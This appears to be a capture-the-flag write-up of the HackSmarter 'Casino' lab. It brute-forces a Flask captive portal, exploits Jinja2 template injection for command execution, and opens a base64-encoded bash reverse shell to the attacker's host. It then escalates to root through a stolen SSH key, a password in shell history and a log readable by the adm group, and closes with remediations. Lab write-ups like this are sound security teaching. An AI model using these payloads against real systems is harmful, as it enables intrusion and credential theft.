+++
date = '2026-12-13T15:08:56+03:00'
draft = false
title = 'Casino — HackSmarter'
tags = ["HackSmarter", "Linux", "Medium", "Flask", "Jinja2", "SSTI", "Burp Suite", "Captive Portal", "Brute Force", "RCE", "Reverse Shell", "SSH", "Lateral Movement", "adm Group", "Log Disclosure", "Privilege Escalation", "CTF Writeup"]
feature = 'feature.png'
showTableOfContents = true
+++

## Overview

Casino is a medium HackSmarter lab where the only starting information is the IP of a WiFi captive portal for the Hack Smarter World resort. The target at `10.1.154.151` exposed a Flask portal on port 80 and two SSH services: port 22 with password authentication disabled, and port 2222 accepting passwords.

The portal authenticated guests using a room number and last name. Its validation errors disclosed the accepted room range, so a Burp Intruder sniper attack over the room numbers with a small list of surnames found a valid reservation. Once authenticated, the profile display name was passed directly into a Jinja2 template, giving server-side template injection. That leaked the Flask `SECRET_KEY` and yielded command execution as `www-data`. From the reverse shell, readable home directories exposed George's SSH key, George's shell history exposed David's password, and David's membership in the `adm` group exposed a root password in a provisioning log.

## Step 1: Reconnaissance and Enumeration

I scanned the target with service detection and default scripts.

```
nmap -sV -sC -p- 10.1.154.151
```

```
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 b4:ca:54:2a:ce:9f:3d:83:f4:9c:a1:4f:0c:31:0c:d2 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBBbeGw8BYEAvwQ9XszIDID8i43V4jU6B5O4m5IrH6nJMy7npEAPzJesa7PCC5GpDcJxl2i5DiWDIaDXEEvqJCBA=
|   256 e2:93:0d:b4:4a:29:a3:36:66:1e:28:1f:0e:18:da:28 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEs+CmUAIw5XPhM5P00AsvQYjmje7RiUUki5QSNhE84d
80/tcp   open  http    syn-ack ttl 61 Werkzeug httpd 3.1.8 (Python 3.10.18)
| http-methods:
|_  Supported Methods: OPTIONS HEAD GET
|_http-title: Did not follow redirect to /login
|_http-server-header: Werkzeug/3.1.8 Python/3.10.18
2222/tcp open  ssh     syn-ack ttl 61 OpenSSH 8.4p1 Debian 5+deb11u7 (protocol 2.0)
| ssh-hostkey:
|   3072 7d:c5:f5:ba:03:3e:f0:76:5c:9d:47:b6:39:b5:c7:a4 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDPPaacRdmjYRrc09e1YOHq8B6HlcsfF9389BldErXZCbOyMVNJEKU4p26qJiI2D3EFCWib/O9xWcWq9OTzNwoj/ejaFm7Kr4m/boJJLBbXxU6jJFRT5JNjnEHqE95c8YY0yVFs1CmIV4KoNCOYdPnIeQ5Exhhr0eAcAUrfOxQP2hcWQH13r4bDl1JTGCP336W5DShrTPWyFir3gVaf3YxvbgyCaY/RZKR38/W4H9ieBP9nm7hf4/00cnSqky8i1aqKxNyHgjKbwsdADfJUoXoTJ+P9P36C9/ZN5TVJAGMfRDUVnq6e0PAeKI+1cmk2cZ/HmTZO9Z7O5Ke+4pmI67Aj5X8tDpAYwX1Qxn4hStc3Bsk8MLtYx1ZwoOL+SXM83qO6F27jTlY+H5poNK7uH0/9GGUQDJpj9SydAIRtJePRv8GFKwb1V7OuFQvtX80LJs0h9LMA5yl+fXlYOiZzQGcGRzcyoxYNEq+XVsMbOo8ItXSmMe5iUTl4A9c6aArM9Bc=
|   256 ed:5d:fa:ea:74:a0:56:b1:39:59:fc:c5:22:1e:5e:bd (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBOYXqo1SuDeYulTFW8dGh/ebvlk4lyYPHwhWKZvP8FVDlpWqPrkqCVEi4aqQF3NGXfcKnQ3WM3Rrcuu0/GveIRU=
|   256 50:31:d9:54:80:42:b8:44:cb:40:66:ea:cf:8f:cf:37 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIWMtXHyJjYnm4rmwcwMnUic9Cf+9LnaxFSfALdNAzb1
```

**Key Findings:**

- Port 22 runs OpenSSH on Ubuntu with password authentication disabled.
- Port 2222 runs a second OpenSSH service on Debian which does allow password authentication.
- Port 80 hosts a Werkzeug/Python application that redirects to `/login`, the WiFi captive portal.

### SSH Authentication Checks

I confirmed the authentication methods offered by both SSH services. Port 22 did not offer password authentication.

![](ssh-auth-disabled-22.png)

Port 2222 did accept passwords, so it was a viable route once credentials were recovered.

![](ssh-auth-2222.png)

### Port 80 - Captive Portal

The login page asked for a room number and a last name.

![](captive-portal-login.png)

The page source had nothing useful. Submitting room 101 with the last name `tester` returned: `Authentication failed. No active reservation matching room and last name.` This confirmed that both values were checked against a reservation record and gave me an oracle for enumeration.

![](auth-failed.png)

Testing the room number in isolation revealed the validation boundaries: the value had to be at least 101.

![](room-minimum.png)

An exaggerated value of 1000 returned `value must be less than or equal to 599`, giving an upper bound of 599.

![](room-maximum.png)

So the search space was 499 room numbers with an unknown last name.

## Step 2: Initial Access via the Captive Portal

Rather than brute-forcing both fields, I settled for a sniper attack: test a small set of plausible surnames and brute-force only the room number for each. I captured the login request in **Burp Suite** and sent it to Intruder with `room_number` marked as the payload position.

![](burp-captured-request.png)

![](intruder-position.png)

The attack type was sniper, and the payload was a number range from 101 to 599.

![](intruder-payload.png)

I tried `bob`, `smith`, `jason` and `tyler`. With `smith` as the last name, room 105 stood out in the results.

![](room-105-hit.png)

Rendering the request confirmed the successful response.

![](burp-render.png)

Using room 105 and the last name `smith`, I authenticated to the WiFi and landed on the guest dashboard.

![](captive-dashboard.png)

## Step 3: Server-Side Template Injection

The settings page allowed changing the display name.

![](settings-name-change.png)

Changing `James Smith` to `James Jones` showed that the two input values were concatenated into a single `display_name` parameter. I captured the request:

```
POST /profile HTTP/1.1
Host: 10.1.154.151
Content-Length: 24
Cache-Control: max-age=0
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Origin: http://10.1.154.151
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://10.1.154.151/profile
Accept-Encoding: gzip, deflate, br
Cookie: session=<REDACTED>
Connection: keep-alive

display_name=James+jones
```

![](profile-post-request.png)

Since the value was reflected back into the input field, I tested template expressions. The nmap scan showed a Python/Werkzeug application and Wappalyzer identified Flask, so Jinja2 syntax was the obvious choice.

```
{{7*12}}
```

The response was `84`, confirming server-side template injection.

![](ssti-math-result.png)

The updated value was also reflected in the input field on the profile page.

![](ssti-input-reflection.png)

The dashboard only showed the raw payload text, so the input field was the reliable place to read command output.

![](ssti-dashboard-raw.png)

### Finding a Working RCE Payload

My first attempt used the classic subclasses chain to run `whoami`.

```
{{ ()|attr('__class__')|attr('__base__')|attr('__subclasses__')()|attr('__getitem__')(418)('whoami', shell=True, stdout=-1)|attr('communicate')()|attr('__getitem__')(0)|attr('decode')('utf-8') }}
```

The server crashed.

![](ssti-crash.png)

I intercepted the request in Burp and changed the `Content-Type` header to `application/json`, which returned a 200 response.

![](json-content-type.png)

The dashboard still showed the raw payload, and the profile page still showed an error, so I looked at the input field again for the evaluated output.

![](dashboard-raw-payload.png)

![](profile-error.png)

A configuration dump confirmed that template expressions were evaluating:

```
{{config.items()}}
```

The output contained the Flask `SECRET_KEY`, which by itself would allow session cookie forgery.

![](config-secret-key.png)

I replayed the request in Burp Repeater to make iteration easier.

![](burp-repeater.png)

A simpler payload used the builtins available through `self` to run a command:

```
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

It returned output showing that the application ran as `www-data`.

![](rce-id-www-data.png)

## Step 4: From RCE to a Shell

I started a **Penelope** listener on my VPN interface.

```
penelope -M
listeners add -i tun0 -p 4444
```

![](penelope-listener.png)

Passing the reverse shell command directly inside `popen()` did not work, so I base64-encoded it to avoid quoting problems.

```
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('echo L2Jpbi9iYXNoIC1pID4mIC9kZXYvdGNwLzEwLjIwMC4xMzAuMjU0LzQ0NDQgMD4mMQ== | base64 -d | bash').read() }}
```

The decoded command was `/bin/bash -i >& /dev/tcp/10.200.130.254/4444 0>&1`, and it connected back to the listener.

![](reverse-shell.png)

Reading `/etc/passwd` identified two interactive accounts.

```
george:x:1000:1000::/home/george:/bin/bash
david:x:1001:1001::/home/david:/bin/bash
```

![](passwd-users.png)

## Step 5: Lateral Movement

The web user had read access to both home directories.

![](home-dirs-readable.png)

George's home directory contained the user flag and a `.ssh` directory with a private key.

![](george-home-ssh-key.png)

![](user-flag.png)

The key failed to authenticate against port 22 but worked on port 2222, the second SSH service.

```
ssh -i id_rsa george@10.1.154.151 -p 2222
```

![](ssh-george-2222.png)

`sudo -l` as George required a password, so I could not use that route directly.

![](george-sudo-l.png)

Reading George's shell history revealed a password he used to access MySQL as David.

![](bash-history-mysql-password.png)

That password worked for the `david` account over SSH on port 2222.

```
ssh david@10.1.154.151 -p 2222
```

![](ssh-david-2222.png)

David had no sudo privileges: `Sorry, user david may not run sudo on 1edfdacd3af7.`

![](david-sudo-l.png)

Checking the account's identity showed that David was a member of the `adm` group.

```
id
```

![](david-id-adm.png)

The `adm` group is intended for system monitoring and traditionally grants read access to many log files under `/var/log`.

![](adm-group-info.png)

## Step 6: Privilege Escalation

I listed the log directory and found a root-owned log file readable by the `adm` group.

```
ls -la /var/log
```

```
-rw-r----- 1 root adm     612 Dec 13 10:02 provisioning.log
```

![](var-log-listing.png)

Reading `provisioning.log` exposed a plaintext root password that had been written during provisioning.

![](provisioning-log-root-password.png)

I used the recovered password to authenticate as root, completing the objective.

![](root-shell.png)

## Conclusion

The attack chain relied on several separate trust failures:

1. The captive portal disclosed validation boundaries through its error messages, reducing the credentials to a small brute-force problem.
2. The guest display name was rendered as Jinja2 template source, allowing SSTI that leaked the Flask `SECRET_KEY` and gave command execution as `www-data`.
3. User home directories and SSH private keys were readable by the web user, allowing access to George's account on the second SSH service.
4. A plaintext password in George's shell history gave access to David.
5. David's `adm` group membership allowed reading a root-owned provisioning log that contained the root password.

To secure the environment, the following remediations are recommended:

- **Avoid verbose validation errors:** return a single generic failure for invalid portal credentials and rate-limit login attempts.
- **Never render user input as a template:** use Jinja2's `render_template` with variables and automatic escaping instead of evaluating submitted strings.
- **Protect application secrets:** rotate the exposed `SECRET_KEY`, keep secrets out of `config` values that templates can enumerate, and invalidate sessions signed with the old key.
- **Isolate the web process:** run the portal in a container with a dedicated unprivileged user and deny unnecessary outbound connections.
- **Restrict home directories:** keep SSH keys in directories that are not readable by the web user, and do not store flags or credentials in home folders.
- **Stop password reuse and history leakage:** use unique credentials per account, and do not type passwords into commands that land in shell history.
- **Audit privileged groups:** limit `adm` membership and ensure log files with sensitive provisioning data are not readable by non-root users.
- **Never write passwords to logs:** provisioning should generate credentials securely and store them in a secrets manager instead of plaintext logs.
